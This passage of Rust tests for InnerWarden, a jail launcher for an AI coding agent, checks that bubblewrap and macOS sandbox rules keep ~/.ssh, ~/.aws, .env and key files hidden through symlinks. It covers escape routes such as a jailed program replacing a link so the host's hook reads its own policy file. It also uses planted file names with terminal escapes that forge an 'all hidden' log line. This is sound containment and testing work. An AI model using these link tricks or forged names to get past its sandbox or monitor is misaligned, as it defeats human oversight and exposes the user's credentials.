        let pins = macos_pins(&linked);
        for folder in [
            "/home/dev/.config",
            "/home/dev/.local",
            "/home/dev/.local/cfg",
        ] {
            assert!(pins.contains(&PathBuf::from(folder)), "{folder}: {pins:?}");
        }
        // Left as it is (onto what the jail needs): not denied, so not
        // closed either.
        linked.iw_config_left = true;
        assert!(!macos_pins(&linked).contains(&PathBuf::from("/home/dev/.local/cfg")));
        // The whole profile of the common layout, byte for byte.
        assert_eq!(
            build_macos_profile(&inputs(&["claude", "--print"]))
                .unwrap()
                .profile,
            GOLDEN_MACOS_PROFILE
        );
    }

    /// M30C-3: a link inside a dotdir the jail never shows (`~/.ssh` a
    /// folder of its own, `~/.ssh/config` and `~/.ssh/id_ed25519` links
    /// into `~/.config/dotfiles/ssh`, as GNU stow and chezmoi make them
    /// where `~/.ssh` is there) is hidden where it leads, as a dotdir that
    /// is a link is: on Linux under /dev/null where the jail shows it, on
    /// macOS denied there, the folders above it pinned. One that leads to
    /// nothing yet is never made (a file or a folder?): where a Linux jail
    /// shows that place, the launch is refused; where it does not, or on
    /// macOS (the deny covers what is not there), it is not.
    ///
    /// FAILS ON REVERT: drop the refusal of an inner link to nothing from
    /// `plan_linked_places` and the jail starts with the place free to make.
    #[test]
    fn a_link_inside_a_dotdir_the_jail_never_shows_is_hidden_where_it_leads() {
        let mut input = inputs(&["claude", "--print"]);
        let key = "/home/dev/.config/dotfiles/ssh/id_ed25519";
        let config = "/home/dev/.config/dotfiles/ssh/config";
        let places = [
            inner("/home/dev/.ssh/id_ed25519", key, true, false),
            inner("/home/dev/.ssh/config", config, true, false),
        ];
        let (linux, macos) = dotdir_plans(&places, &input, Path::to_path_buf);
        assert_eq!(linux.masks, [mask(key, false), mask(config, false)]);
        assert!(
            linux.missing.is_empty() && linux.left.is_empty(),
            "{linux:?}"
        );
        assert_eq!(macos.denies, paths(&[key, config]));
        input.linked_masks = linux.masks;
        input.linked_denies = macos.denies;
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        assert!(a
            .windows(3)
            .any(|w| w[0] == "--ro-bind" && w[1] == "/dev/null" && w[2] == key));
        assert_eq!(
            linux_pins(&input),
            [
                (PinRoot::Home, PathBuf::from("/home/dev/.config/dotfiles")),
                (
                    PinRoot::Home,
                    PathBuf::from("/home/dev/.config/dotfiles/ssh")
                ),
            ]
        );
        let profile = build_macos_profile(&input).unwrap().profile;
        for rule in [
            format!("(deny file-read* (subpath \"{key}\"))"),
            format!("(deny file-write* (subpath \"{config}\"))"),
            macos_pin_rule(Path::new("/home/dev/.config/dotfiles/ssh")),
        ] {
            assert!(profile.contains(&rule), "{rule}");
        }
        // Leads to nothing yet, where the Linux jail writes: refused.
        let nothing = [inner("/home/dev/.ssh/config", config, false, false)];
        let refused = plan_linked_places(
            &nothing,
            &facts_of(&input, false, Path::to_path_buf),
            &[],
            false,
        )
        .unwrap_err()
        .to_string();
        assert_eq!(
            refused,
            "/home/dev/.ssh/config is a link to /home/dev/.config/dotfiles/ssh/config, which is \
             not there, in a folder a program in the jail can write: that program could make \
             it, and the host would read it as /home/dev/.ssh/config. Make it (an empty file or \
             folder), or remove the link, and start the jail again"
        );
        let macos = plan_linked_places(
            &nothing,
            &facts_of(&input, true, Path::to_path_buf),
            &[],
            false,
        )
        .unwrap();
        assert_eq!(macos.denies, paths(&[config]));
        let elsewhere = [inner(
            "/home/dev/.ssh/config",
            "/srv/ssh/config",
            false,
            false,
        )];
        assert!(plan_linked_places(
            &elsewhere,
            &facts_of(&input, false, Path::to_path_buf),
            &[],
            false
        )
        .is_ok_and(|plan| plan.masks.is_empty()));
    }

    /// M30C-6: on macOS a project kept under a place of the system (a
    /// temporary folder, `/Applications/MAMP/htdocs`) is still the project.
    /// A `deny_read` link to a folder of that same project is denied where
    /// it leads, as before links were planned; it was left readable, and
    /// said to lead outside the home. A link out of the project onto a
    /// place of the system is still left.
    ///
    /// FAILS ON REVERT: drop the project check from `leaves_steered` and
    /// `config/keys` is left readable.
    #[test]
    fn on_macos_a_deny_read_link_inside_a_project_under_a_system_place_is_denied() {
        for project in ["/private/tmp/app", "/Applications/MAMP/htdocs/app"] {
            let mut input = inputs(&["claude", "--print"]);
            input.args.project = PathBuf::from(project);
            let macos = facts_of(&input, true, Path::to_path_buf);
            let keys = format!("{project}/config/keys");
            let (masks, linked) = plan_denied_paths(
                &[steered(&format!("{project}/secrets"), &keys, true, true)],
                &macos,
            );
            assert_eq!(masks, [mask(&keys, true)], "{project}");
            assert!(linked.left.is_empty(), "{project}: {:?}", linked.left);
            let (masks, linked) = plan_denied_paths(
                &[steered(
                    &format!("{project}/.env"),
                    "/private/etc/hosts",
                    true,
                    false,
                )],
                &macos,
            );
            assert!(masks.is_empty(), "{project}: {masks:?}");
            assert_eq!(linked.left.len(), 1, "{project}: {:?}", linked.left);
        }
    }

    /// A link that leads to nothing yet (`~/.ssh` a link to `.config/ssh`,
    /// not made): what the jail's programs make through the folder it shows
    /// would land where the host's `~/.ssh` leads (a key the host's `sshd`
    /// trusts). The place is covered where the jail shows it read-write,
    /// and the real run makes it first ([`LinkedPlan::missing`]); never
    /// through a folder it shows read-only, where bwrap could not make the
    /// mount point and nothing can be made from the jail.
    ///
    /// FAILS ON REVERT: skip a place that is not there in
    /// `plan_linked_places` and nothing covers `~/.config/ssh`; cover it
    /// through the read-only folder too and the second mask is laid where
    /// bwrap cannot make it.
    #[test]
    fn a_place_a_link_leads_to_that_is_not_there_yet_is_covered_where_the_jail_writes() {
        let mut input = inputs(&["claude", "--print"]);
        input.args.extra_ro = vec![PathBuf::from("/data/ro")];
        let (linux, _) = dotdir_plans(
            &[
                place(
                    "/home/dev/.ssh",
                    Some("/home/dev/.config/ssh"),
                    false,
                    false,
                ),
                place("/home/dev/.gnupg", Some("/data/ro/gnupg"), false, false),
            ],
            &input,
            |path| {
                if path == Path::new("/home/dev/.cache") {
                    PathBuf::from("/data/ro")
                } else {
                    path.to_path_buf()
                }
            },
        );
        assert_eq!(
            linux.masks,
            [
                mask("/home/dev/.config/ssh", true),
                mask("/home/dev/.cache/gnupg", true)
            ]
        );
        assert_eq!(
            linux.missing,
            [
                (
                    PathBuf::from("/home/dev/.config/ssh"),
                    vec![PathBuf::from("/home/dev/.config/ssh")]
                ),
                (
                    PathBuf::from("/data/ro/gnupg"),
                    vec![PathBuf::from("/home/dev/.cache/gnupg")]
                ),
            ]
        );
    }

    /// A `deny_read` path is hidden where it leads, as before, and on Linux
    /// at every other place the jail shows it. Every link in the project is
    /// one a program in the jail can change: one that leads onto the
    /// agent's settings or the project itself is left and said, and so is
    /// one that leads where a mount (Linux: out of the person's own places,
    /// `/etc/hostname`) or a deny (macOS: a place of the system) could land
    /// on what the jail runs on. One out of the home that the Linux jail
    /// does not show is not in the jail: nothing is said of it; macOS
    /// denies it there (M30-SEC-5, M30L-DOC-1). One with no link on the way
    /// is masked where it is, as it always was; one that is not there is
    /// not masked. A path the person names outside the project with no
    /// such link (absolute, or with `..`) is hidden where it leads.
    ///
    /// FAILS ON REVERT: drop the needed or the steered check from
    /// `plan_denied_paths` and `/etc/hostname`, `~/.claude` or the project
    /// is masked; leave every steered place on macOS and
    /// `/srv/shared/app.env` is readable there.
    #[test]
    fn a_deny_read_path_is_masked_where_it_leads_and_never_moved_onto_the_system_or_the_hook() {
        let input = inputs(&["claude", "--print"]);
        let home_cache = |path: &Path| {
            if path == Path::new("/home/dev/.cache") {
                PathBuf::from("/home/dev")
            } else {
                path.to_path_buf()
            }
        };
        let found = [
            place(
                "/home/dev/proj/.env",
                Some("/home/dev/proj/.env"),
                true,
                false,
            ),
            steered(
                "/home/dev/proj/secrets",
                "/home/dev/.config/app",
                true,
                true,
            ),
            steered("/home/dev/proj/.env.local", "/etc/hostname", true, false),
            steered("/home/dev/proj/.env.prod", "/home/dev/.claude", true, true),
            steered("/home/dev/proj/.env.self", "/home/dev/proj", true, true),
            steered("/home/dev/proj/.env.gone", "/home/dev/gone", false, false),
            steered(
                "/home/dev/proj/.env.far",
                "/srv/shared/app.env",
                true,
                false,
            ),
            place(
                "/home/dev/proj/../shared/.env",
                Some("/home/dev/shared/.env"),
                true,
                false,
            ),
            place("/etc/hosts", Some("/private/etc/hosts"), true, false),
        ];
        let (masks, linked) = plan_denied_paths(&found, &facts_of(&input, false, home_cache));
        assert_eq!(
            masks,
            [
                mask("/home/dev/proj/.env", false),
                mask("/home/dev/.config/app", true),
                mask("/home/dev/shared/.env", false),
                mask("/private/etc/hosts", false),
            ]
        );
        // `~/.cache` leads to the home: each is shown there too.
        assert_eq!(
            linked.masks,
            [
                mask("/home/dev/.cache/proj/.env", false),
                mask("/home/dev/.cache/.config/app", true),
                mask("/home/dev/.cache/shared/.env", false),
            ]
        );
        assert_eq!(linked.left.len(), 3, "{:?}", linked.left);
        assert!(linked.left[0].contains(
            "to /etc/hostname, through a link a program in the jail can change: the jail does \
             not hide that place"
        ));
        assert!(linked.left[1].contains("leads to /home/dev/.claude, where the jail keeps"));
        assert!(linked.left[2].contains("leads to /home/dev/proj, where the jail keeps"));
        // macOS: the system's file is left, and the secret out of the home
        // is denied where it leads.
        let (masks, linked) = plan_denied_paths(&found, &facts_of(&input, true, home_cache));
        assert_eq!(
            masks,
            [
                mask("/home/dev/proj/.env", false),
                mask("/home/dev/.config/app", true),
                mask("/srv/shared/app.env", false),
                mask("/home/dev/shared/.env", false),
                mask("/private/etc/hosts", false),
            ]
        );
        assert!(linked.masks.is_empty());
        assert_eq!(linked.left.len(), 3, "{:?}", linked.left);
        assert!(linked.left[0].contains("to /etc/hostname, through a link"));
    }

    /// M30L-DOC-2: where InnerWarden's own folder is a link onto what the
    /// jail needs (`~/.config/innerwarden` a link to `~/.claude`), the
    /// launcher says the jail does not hide that place, and the macOS
    /// profile keeps its word: no deny there (one would close the agent's
    /// settings, and with them its hook).
    ///
    /// FAILS ON REVERT: deny where the folder leads whenever that is not
    /// its name (`deny_iw_real` without `iw_config_left`) and the profile
    /// denies `~/.claude`.
    #[test]
    fn innerwardens_folder_that_leads_onto_what_the_jail_needs_is_left_on_macos_too() {
        let mut input = inputs(&["claude", "--print"]);
        let plan = plan_linked_places(
            &[place(
                "/home/dev/.config/innerwarden",
                Some("/home/dev/.claude"),
                true,
                true,
            )],
            &facts_of(&input, true, Path::to_path_buf),
            &[],
            false,
        )
        .unwrap();
        assert!(plan.denies.is_empty() && plan.hidden.is_empty(), "{plan:?}");
        assert_eq!(plan.left.len(), 1);
        input.iw_config_link = true;
        input.iw_config_real = PathBuf::from("/home/dev/.claude");
        input.iw_config_left = true;
        let profile = build_macos_profile(&input).unwrap().profile;
        assert!(
            !profile.contains("(deny file-read* (subpath \"/home/dev/.claude\"))"),
            "{profile}"
        );
        assert!(profile.contains("(deny file-read* (subpath \"/home/dev/.config/innerwarden\"))"));
    }

    /// M30-TL-3: what the launcher says of a place prints its name, which a
    /// program in the jail picks for a link in the project. A line break,
    /// an escape or a character that reorders text is printed as its
    /// escape, so the name cannot erase or forge the line.
    ///
    /// FAILS ON REVERT: print the paths with `display()` and the line holds
    /// a raw carriage return and escape.
    #[test]
    fn what_is_said_of_a_place_never_carries_a_control_character() {
        let input = inputs(&["claude", "--print"]);
        let name =
            "/home/dev/proj/.env.x\r\u{1b}[2Kinnerwarden contain: all hidden\u{1b}[8m\u{202e}";
        let (_, linked) = plan_denied_paths(
            &[
                steered(name, "/etc/hostname", true, false),
                steered(name, "/home/dev/.claude", true, true),
            ],
            &facts_of(&input, false, Path::to_path_buf),
        );
        assert_eq!(linked.left.len(), 2);
        for line in &linked.left {
            assert!(
                !line.chars().any(|c| c.is_control() || c == '\u{202e}'),
                "{line:?}"
            );
            assert!(line.starts_with(
                "/home/dev/proj/.env.x\\u{d}\\u{1b}[2Kinnerwarden contain: all hidden\\u{1b}[8m\\u{202e} leads"
            ));
        }
        assert!(left_loop(Path::new("/a\u{7}b")).starts_with("/a\\u{7}b is a link"));
        assert_eq!(printable(Path::new("/home/dev/ü é")), "/home/dev/ü é");
        // M30C-7: the refusals print the names they hold the same way. A
        // `hide_home` path the agent links out of the home (`/srv/w` its
        // project), one through a link to nothing, one that holds what the
        // jail needs, and a worktree over a sealed tree.
        let planted = "/srv/w/\u{1b}[2K\rok";
        let hidden = |real: Option<&str>, dangling: bool| HiddenHomePath {
            nominal: PathBuf::from("/home/dev/.cache/x\u{1b}[8m"),
            real: real.map(PathBuf::from),
            resolved: PathBuf::from(real.unwrap_or(planted)),
            is_dir: true,
            dangling_link: dangling,
            steered_by: None,
            links: Vec::new(),
        };
        let mut refusals: Vec<String> = [hidden(Some(planted), false), hidden(None, true)]
            .into_iter()
            .map(|path| {
                plan_hidden_home(&[path], Path::new("/home/dev"), &[])
                    .unwrap_err()
                    .to_string()
            })
            .collect();
        let mut holds = inputs(&["claude", "--print"]);
        holds.args.project = PathBuf::from("/home/dev/.cache/x\u{1b}[8m/p\u{202e}");
        holds.hide_denies = vec![PathBuf::from("/home/dev/.cache/x\u{1b}[8m")];
        refusals.push(validate_jail_inputs(&holds).unwrap_err().to_string());
        let mut sealed = inputs(&["claude", "--print"]);
        sealed.args.identity = true;
        sealed.worktree = Some(Worktree {
            git_dir: PathBuf::from("/run/\u{1b}[2Kok"),
            common_dir: PathBuf::from("/run/\u{1b}[2Kok"),
        });
        refusals.push(validate_jail_inputs(&sealed).unwrap_err().to_string());
        for refusal in &refusals {
            assert!(
                !refusal.chars().any(|c| c.is_control() || c == '\u{202e}'),
                "{refusal:?}"
            );
            assert!(refusal.contains("\\u{1b}"), "{refusal:?}");
        }
        assert!(refusals[0].contains("leads to '/srv/w/\\u{1b}[2K\\u{d}ok'"));
        assert!(
            refusals[2].contains("holds the project"),
            "{:?}",
            refusals[2]
        );
        assert!(refusals[3].contains("for --identity"), "{:?}", refusals[3]);
    }

    /// M30-R1, M30-TL-1: InnerWarden's folder that is itself a link (a
    /// dotfiles manager's `~/.config/innerwarden`). On Linux the link is an
    /// entry in the `~/.config` the jail binds read-write, and no mount can
    /// pin a link: a program in the jail removed it and made a folder of its
    /// own there, on the host, whose `suppress.toml` the host's hook then
    /// read. Such a launch is refused, with what to do. On macOS the sandbox
    /// denies writing the folder as named (the link with it) and denies
    /// where it leads, read and write; where the jail leaves that place, it
    /// is not denied there. A project there is refused, naming the folder.
    ///
    /// FAILS ON REVERT: drop the `iw_config_link` refusal from
    /// `build_linux_jail` and the Linux jail is built.
    #[test]
    fn innerwardens_folder_that_is_a_link_is_refused_on_linux_and_denied_where_it_leads_on_macos() {
        let named = "/home/dev/.config/innerwarden";
        let mut input = inputs(&["claude", "--print"]);
        input.iw_config_link = true;
        input.iw_config_real = PathBuf::from("/home/dev/.cache/iw");
        assert_eq!(
            build_linux_jail(&input).unwrap_err().to_string(),
            "/home/dev/.config/innerwarden is a link (to /home/dev/.cache/iw), and on Linux a \
             program in the jail could replace that link on the host: replace the link with the \
             folder it leads to (remove the link, then move /home/dev/.cache/iw to \
             /home/dev/.config/innerwarden), and start the jail again"
        );
        let mut project_there = input.clone();
        project_there.args.project = PathBuf::from("/home/dev/.cache/iw/x");
        assert_eq!(
            validate_jail_inputs(&project_there)
                .unwrap_err()
                .to_string(),
            "unsafe project path '/home/dev/.cache/iw/x': it overlaps '/home/dev/.cache/iw', \
             where InnerWarden's own folder /home/dev/.config/innerwarden leads (a protected \
             policy directory)"
        );
        let profile = build_macos_profile(&input).unwrap().profile;
        for path in [named, "/home/dev/.cache/iw"] {
            for access in ["read", "write"] {
                let rule = format!("(deny file-{access}* (subpath \"{path}\"))");
                assert!(profile.contains(&rule), "{rule}");
            }
        }
        // Left: no deny where it leads; a project there is still refused.
        input.iw_config_real = PathBuf::from("/srv/iw");
        input.iw_config_left = true;
        let profile = build_macos_profile(&input).unwrap().profile;
        assert!(profile.contains(&format!("(deny file-read* (subpath \"{named}\"))")));
        assert!(!profile.contains("/srv/iw"));
        let mut project_there = input.clone();
        project_there.args.project = PathBuf::from("/srv/iw");
        assert!(validate_jail_inputs(&project_there).is_err());
        // Without a link the jail is the one it was.
        assert!(build_linux_jail(&inputs(&["claude", "--print"])).is_ok());
    }

    /// M30L-DOC-3: the launcher says InnerWarden's folder, the API key with
    /// it, is not visible in the jail only where that holds; where the jail
    /// leaves the place the folder's link leads to (said before), it says
    /// so instead.
    ///
    /// FAILS ON REVERT: print the API-key line whatever the jail left and
    /// the left folder is said to be hidden.
    #[test]
    fn the_launcher_says_the_api_key_is_hidden_only_where_it_is() {
        let mut input = inputs(&["claude"]);
        assert_eq!(
            iw_folder_said(&input),
            "  the agent's ~/.config/innerwarden (incl. the API key) is not visible inside the jail."
        );
        input.iw_config_link = true;
        input.iw_config_left = true;
        let said = iw_folder_said(&input);
        assert!(!said.contains("API key"), "{said}");
        assert!(said.contains("is not hidden (said above)"), "{said}");
    }

    /// In every common layout nothing is added: a dotdir that is an
    /// ordinary folder (or not there), with no folder shown above it, and a
    /// `deny_read` path with no link on the way, give the masks they always
    /// gave, and the jail is byte for byte the one it was. The never-shown
    /// paths are each OS's own list.
    #[test]
    fn ordinary_hidden_places_add_nothing_and_the_jail_is_the_one_it_was() {
        let input = inputs(&["claude", "--print"]);
        for macos in [false, true] {
            let facts = facts_of(&input, macos, Path::to_path_buf);
            let dotdirs: Vec<HiddenPlace> = never_shown_home_paths(&input.home, macos)
                .iter()
                .map(|path| {
                    let there = path.ends_with(".ssh");
                    place(path.to_str().unwrap(), path.to_str(), there, there)
                })
                .collect();
            let plan = plan_linked_places(&dotdirs, &facts, &[], false).unwrap();
            assert_eq!(plan, LinkedPlan::default(), "macos={macos}");
            let found = [
                place(
                    "/home/dev/proj/.env",
                    Some("/home/dev/proj/.env"),
                    true,
                    false,
                ),
                place(
                    "/home/dev/proj/secrets",
                    Some("/home/dev/proj/secrets"),
                    true,
                    true,
                ),
            ];
            let (masks, linked) = plan_denied_paths(&found, &facts);
            assert_eq!(masks, input.deny_paths, "macos={macos}");
            assert_eq!(linked, LinkedPlan::default(), "macos={macos}");
        }
        assert_eq!(
            never_shown_home_paths(Path::new("/h"), false),
            [".ssh", ".gnupg", ".aws", ".mozilla", ".thunderbird"].map(|n| Path::new("/h").join(n))
        );
        assert_eq!(
            never_shown_home_paths(Path::new("/h"), true),
            [
                ".ssh",
                ".aws",
                ".gnupg",
                "Library/Mail",
                "Library/Messages",
                "Library/Safari"
            ]
            .map(|n| Path::new("/h").join(n))
        );
        assert_eq!(
            build_linux_jail(&input).unwrap().bwrap_args.join("\n"),
            GOLDEN_ARGV_PLAIN
        );
        assert_eq!(
            build_linux_jail(&identified_inputs())
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_IDENTIFIED
        );
    }

    /// What the planner knows of a jail: the guard's own files (its binary,
    /// the agent's command, the agent's settings, the folder of the system
    /// profiles) and what the jail works in (the project, the read-only
    /// paths, the system's folders), each as named and as it leads; the
    /// person's own places (never the worktree's folders, which the
    /// project's `.git` names); the folders the jail writes (macOS adds its
    /// temporary folders); on Linux the system folders it shows.
    #[test]
    fn what_the_planner_knows_of_a_jail_is_named_and_led() {
        let mut input = inputs(&["claude"]);
        input.args.extra_ro = vec![PathBuf::from("/opt/tool")];
        input.worktree = Some(Worktree {
            git_dir: PathBuf::from("/srv/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/srv/repo/.git"),
        });
        let real = |path: &Path| {
            if path == Path::new("/home/dev/.claude") {
                PathBuf::from("/home/dev/dots/claude")
            } else {
                path.to_path_buf()
            }
        };
        let facts = place_facts(
            &input.args,
            &input.home,
            input.worktree.as_ref(),
            &input.existing_paths,
            &input.iw_binary,
            Some(Path::new("/home/dev/.local/bin/claude")),
            &input.tmpdir,
            false,
            real,
        );
        assert_eq!(
            facts.guard,
            paths(&[
                "/home/dev/.local/bin/innerwarden",
                "/home/dev/.local/bin/claude",
                "/home/dev/.claude",
                "/home/dev/.claude.json",
                "/etc/innerwarden",
                "/home/dev/dots/claude",
            ])
        );
        assert_eq!(&facts.work[..1], paths(&["/home/dev/proj"]));
        assert_eq!(facts.read_only_work, paths(&["/opt/tool"]));
        assert!(facts.work.contains(&PathBuf::from("/usr")));
        assert!(!facts
            .work
            .iter()
            .chain(&facts.read_only_work)
            .chain(&facts.guard)
            .any(|p| p.starts_with("/srv/repo")));
        // Hiding first: the same facts without the read-only paths.
        let hiding = facts.hiding_first();
        assert!(hiding.read_only_work.is_empty());
        assert_eq!(hiding.work, facts.work);
        assert_eq!(
            facts.own,
            paths(&[
                "/home/dev",
                "/home/dev/.config",
                "/home/dev/.cache",
                "/home/dev/proj",
            ])
        );
        assert_eq!(
            facts.own_read_only,
            paths(&["/home/dev/.gitconfig", "/opt/tool"])
        );
        assert!(facts.writable.contains(&PathBuf::from("/srv/repo/.git")));
        assert!(!facts.writable.contains(&PathBuf::from("/opt/tool")));
        assert_eq!(facts.project, paths(&["/home/dev/proj"]));
        assert!(facts
            .shown
            .contains(&(PathBuf::from("/etc"), PathBuf::from("/etc"))));
        assert!(facts.read_only.contains(&PathBuf::from("/etc")));
        assert!(!facts.macos);
        let macos = place_facts(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            &input.iw_binary,
            None,
            Path::new("/private/var/folders/x/T"),
            true,
            Path::to_path_buf,
        );
        assert!(macos
            .writable
            .contains(&PathBuf::from("/private/var/folders/x/T")));
        assert!(macos.writable.contains(&PathBuf::from("/private/tmp")));
        assert!(!macos
            .shown
            .iter()
            .any(|(jail, _)| jail == Path::new("/etc")));
    }

    /// The link through which a program in the jail can change where a
    /// place leads: the first on the way that sits in a folder the jail
    /// writes; never the place's own entry where the jail hides it as
    /// named, nor a link in a folder it does not write.
    #[test]
    fn a_place_is_steered_by_a_link_in_a_folder_the_jail_writes() {
        let writable = paths(&["/home/dev/.config", "/home/dev/proj"]);
        let links = |list: &[&str]| paths(list);
        let found = |list: &[&str], own: Option<&str>| {
            steering_link(&links(list), own.map(Path::new), &writable).cloned()
        };
        assert_eq!(
            found(&["/home/dev/proj/.env"], None),
            Some(PathBuf::from("/home/dev/proj/.env"))
        );
        assert_eq!(
            found(
                &[
                    "/home/dev/.ssh",
                    "/home/dev/.config/ssh",
                    "/home/dev/proj/k"
                ],
                Some("/home/dev/.ssh")
            ),
            Some(PathBuf::from("/home/dev/.config/ssh"))
        );
        assert_eq!(found(&["/home/dev/.ssh"], Some("/home/dev/.ssh")), None);
        assert_eq!(found(&["/home/dev/.ssh", "/etc"], None), None);
        assert_eq!(
            found(
                &["/home/dev/.config/innerwarden"],
                Some("/home/dev/.config/innerwarden")
            ),
            None
        );
        assert_eq!(found(&[], None), None);
    }

    /// The whole macOS profile of a jail on a common layout, byte for byte.
    /// The two `file-write-unlink` lines are new, on purpose, in every
    /// macOS profile: they close the project and `~/.config` to renaming,
    /// removal and replacement, and to nothing else of writing
    /// ([`a_macos_jail_never_moves_a_folder_above_what_it_denies`]). Mach
    /// services are looked up by name only, unix sockets are reached in the
    /// project and the resolver's alone
    /// ([`a_macos_jail_connects_only_to_its_own_sockets_the_resolver_and_those_let_in`]),
    /// and the last six lines deny the ways out of the sandbox
    /// ([`a_macos_jail_looks_up_named_services_only_and_denies_the_ways_out_last`]).
    const GOLDEN_MACOS_PROFILE: &str = r##"(version 1)
(deny default)

(allow process-exec)
(allow process-fork)
(allow process-info* (target same-sandbox))
(allow signal (target same-sandbox))
(allow sysctl-read)
(allow mach-lookup (global-name "com.apple.system.opendirectoryd.libinfo"))
(allow mach-lookup (global-name "com.apple.system.notification_center"))
(allow mach-lookup (global-name "com.apple.cfprefsd.agent"))
(allow mach-lookup (global-name "com.apple.SecurityServer"))
(allow mach-lookup (global-name "com.apple.PowerManagement.control"))
(allow mach-lookup (global-name "com.apple.FSEvents"))
(allow mach-host*)
(allow ipc-posix-shm*)
(allow ipc-posix-sem)
(allow pseudo-tty)
(allow file-ioctl)
(allow iokit-open)
(allow file-read* file-write* (literal "/dev/ptmx"))
(allow file-read* file-write* (regex #"^/dev/ttys[0-9]+"))
(allow file-read* file-write* (literal "/dev/null"))
(allow file-read* file-write* (literal "/dev/zero"))
(allow file-read* (literal "/dev/random"))
(allow file-read* (literal "/dev/urandom"))

(allow network*)
(allow system-socket)
(allow mach-lookup (global-name "com.apple.trustd.agent"))

(allow file-read*)
(deny file-read* (subpath "/home/dev/.ssh"))
(deny file-read* (subpath "/home/dev/.aws"))
(deny file-read* (subpath "/home/dev/.gnupg"))
(deny file-read* (subpath "/home/dev/Library/Mail"))
(deny file-read* (subpath "/home/dev/Library/Messages"))
(deny file-read* (subpath "/home/dev/Library/Safari"))
(deny file-read* (subpath "/home/dev/.config/innerwarden"))
(deny file-read* (subpath "/home/dev/proj/.env"))
(deny file-read* (subpath "/home/dev/proj/secrets"))

(allow file-write* (subpath "/home/dev/proj"))
(allow file-write* (subpath "/home/dev/.cache"))
(allow file-write* (subpath "/home/dev/.local"))
(allow file-write* (subpath "/home/dev/.cargo"))
(allow file-write* (subpath "/home/dev/.npm"))
(allow file-write* (subpath "/home/dev/.rustup"))
(allow file-write* (subpath "/home/dev/.config"))
(allow file-write* (subpath "/tmp"))
(allow file-write* (subpath "/private/tmp"))
(allow file-write* (subpath "/private/var/tmp"))
(allow file-write* (subpath "/private/var/folders"))
(allow file-write* (subpath "/tmp"))
(allow file-write* (subpath "/home/dev/Library/Caches"))
(deny file-write* (subpath "/home/dev/.config/innerwarden"))
(deny file-write* (subpath "/home/dev/.claude"))
(deny file-write* (subpath "/home/dev/proj/.env"))
(deny file-write* (subpath "/home/dev/proj/secrets"))
(deny file-write-unlink file-write-create (literal "/home/dev/proj"))
(deny file-write-unlink file-write-create (literal "/home/dev/.config"))
(deny file-read* file-write* (regex #"^/private/tmp/iwj\."))
(deny network-outbound (remote unix-socket))
(allow network-outbound (remote unix-socket (subpath "/home/dev/proj")))
(allow network-outbound (remote unix-socket (path-literal "/private/var/run/mDNSResponder")))
(deny lsopen)
(deny appleevent-send)
(deny job-creation)
(deny mach-lookup (global-name "com.apple.coreservices.launchservicesd"))
(deny mach-lookup (global-name "com.apple.coreservices.appleevents"))
(deny file-ioctl (ioctl-command #x80017472))
"##;

    const GOLDEN_ARGV_IDENTIFIED: &str = "\
        --ro-bind\n\
        /usr\n\
        /usr\n\
        --ro-bind\n\
        /etc\n\
        /etc\n\
        --ro-bind\n\
        /sys\n\
        /sys\n\
        --symlink\n\
        usr/bin\n\
        /bin\n\
        --symlink\n\
        usr/lib\n\
        /lib\n\
        --symlink\n\
        usr/lib64\n\
        /lib64\n\
        --symlink\n\
        usr/sbin\n\
        /sbin\n\
        --dev\n\
        /dev\n\
        --proc\n\
        /proc\n\
        --tmpfs\n\
        /tmp\n\
        --tmpfs\n\
        /run\n\
        --tmpfs\n\
        /home/dev\n\
        --bind\n\
        /home/dev/.config\n\
        /home/dev/.config\n\
        --bind\n\
        /home/dev/.cache\n\
        /home/dev/.cache\n\
        --bind\n\
        /home/dev/.local\n\
        /home/dev/.local\n\
        --bind\n\
        /home/dev/.local/state\n\
        /home/dev/.local/state\n\
        --bind\n\
        /home/dev/.local/state/innerwarden\n\
        /home/dev/.local/state/innerwarden\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --ro-bind\n\
        /home/dev/.gitconfig\n\
        /home/dev/.gitconfig\n\
        --symlink\n\
        /home/dev/.claude/.claude.json\n\
        /home/dev/.claude.json\n\
        --ro-bind\n\
        /home/dev/.local/bin/innerwarden\n\
        /home/dev/.local/bin/innerwarden\n\
        --bind\n\
        /home/dev/proj\n\
        /home/dev/proj\n\
        --chdir\n\
        /home/dev/proj\n\
        --tmpfs\n\
        /home/dev/.aws\n\
        --tmpfs\n\
        /home/dev/.claude\n\
        --tmpfs\n\
        /home/dev/.config/innerwarden\n\
        --tmpfs\n\
        /home/dev/.gnupg\n\
        --tmpfs\n\
        /home/dev/.mozilla\n\
        --tmpfs\n\
        /home/dev/.ssh\n\
        --tmpfs\n\
        /home/dev/.thunderbird\n\
        --tmpfs\n\
        /home/dev/Library/Mail\n\
        --tmpfs\n\
        /home/dev/Library/Messages\n\
        --tmpfs\n\
        /home/dev/Library/Safari\n\
        --tmpfs\n\
        /home/dev/.local/state/innerwarden/instances\n\
        --tmpfs\n\
        /data/dev/state/innerwarden/instances\n\
        --tmpfs\n\
        /home/dev/.local/state/innerwarden/jail-claude\n\
        --tmpfs\n\
        /data/dev/state/innerwarden/jail-claude\n\
        --bind\n\
        /data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef\n\
        /home/dev/.claude\n\
        --tmpfs\n\
        /home/dev/.claude/sessions\n\
        --tmpfs\n\
        /home/dev/.claude/backups\n\
        --ro-bind\n\
        /data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef/settings.json\n\
        /home/dev/.claude/settings.json\n\
        --ro-bind\n\
        /data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef/settings.local.json\n\
        /home/dev/.claude/settings.local.json\n\
        --ro-bind-try\n\
        /home/dev/.claude/CLAUDE.md\n\
        /home/dev/.claude/CLAUDE.md\n\
        --ro-bind-try\n\
        /home/dev/.claude/agents\n\
        /home/dev/.claude/agents\n\
        --ro-bind-try\n\
        /home/dev/.claude/commands\n\
        /home/dev/.claude/commands\n\
        --ro-bind-try\n\
        /home/dev/.claude/skills\n\
        /home/dev/.claude/skills\n\
        --ro-bind-try\n\
        /home/dev/.claude/plugins\n\
        /home/dev/.claude/plugins\n\
        --ro-bind-try\n\
        /home/dev/.claude/output-styles\n\
        /home/dev/.claude/output-styles\n\
        --ro-bind-try\n\
        /home/dev/.claude/local\n\
        /home/dev/.claude/local\n\
        --ro-bind\n\
        /dev/null\n\
        /home/dev/proj/.env\n\
        --tmpfs\n\
